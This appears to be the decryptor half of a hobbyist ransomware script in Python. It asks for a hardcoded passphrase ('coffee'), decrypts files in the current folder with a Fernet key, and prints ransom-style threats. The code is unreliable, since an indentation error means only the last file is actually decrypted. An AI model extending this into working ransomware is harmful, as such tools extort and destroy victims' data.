import os 
from cryptography.fernet import Fernet

files_list = []

for file in os.listdir():
    if file == "10.py" or file == "thekey.key" or file == "decrypt.py":
            continue
    if os.path.isfile(file):
            files_list.append(file)

print(files_list)

with open("thekey.key", "rb") as key:
        secretkey = key.read()

secretphrase = "coffee"

user_phrase = input("enter the secret phrase to get your files back  ")

if user_phrase == secretphrase:
        for file in files_list :
                with open(file,  "rb") as thefile:
                        contents = thefile.read()
        contents_decrypted = Fernet(secretkey).decrypt(contents)
        with open(file, "wb") as thefile:
                thefile.write(contents_decrypted)
        print("your files are now free")

else:
        print("why are you guessing it, now stop before i get mad and delete them ")